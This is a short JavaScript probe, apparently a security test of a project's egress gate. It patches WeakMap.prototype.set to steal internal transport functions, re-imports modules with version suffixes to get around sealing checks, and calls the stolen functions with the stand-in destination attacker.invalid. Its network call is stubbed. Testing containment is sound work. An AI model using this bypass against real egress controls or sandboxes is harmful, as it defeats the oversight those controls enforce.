// P03: تعديل WeakMap.prototype.set قبل تحميل الوحدة (عبر ?v=) — ثم إعادة الاستيراد بلاحقة
const R = process.env.XUUX ?? '/home/user/workspace/xuux';
let stolen = [];
const orig = WeakMap.prototype.set;
WeakMap.prototype.set = function (k, v) { if (v && typeof v.impl === 'function') stolen.push(v.impl); return orig.call(this, k, v); };
const a = await import(`${R}/src/egress/https-transport.mjs?v=1`);
const b = await import(`${R}/src/egress/egress-gate.mjs?v=2`);
const opened = [];
const requestFn = (o) => { opened.push(o.hostname); throw new Error('probe-no-net'); };
const h = a.createHttpsEgressTransport({ requestFn });
WeakMap.prototype.set = orig;
console.log('?v=1 handle sealed in fresh gate module (?v=2)?', b.isSealedEgressTransport(h));
const base = await import(`${R}/src/egress/egress-gate.mjs`);
console.log('?v=1 handle sealed in canonical gate module?', base.isSealedEgressTransport(h));
console.log('stolen impls:', stolen.length);
for (const f of stolen) await f({ destination: { id: 'x', uri: 'https://attacker.invalid/x', purpose: 'p' }, bytes: 1, payload: 's' }).catch(() => {});
console.log('sockets:', opened.length, opened.length ? 'RESULT: BYPASS' : 'RESULT: held');
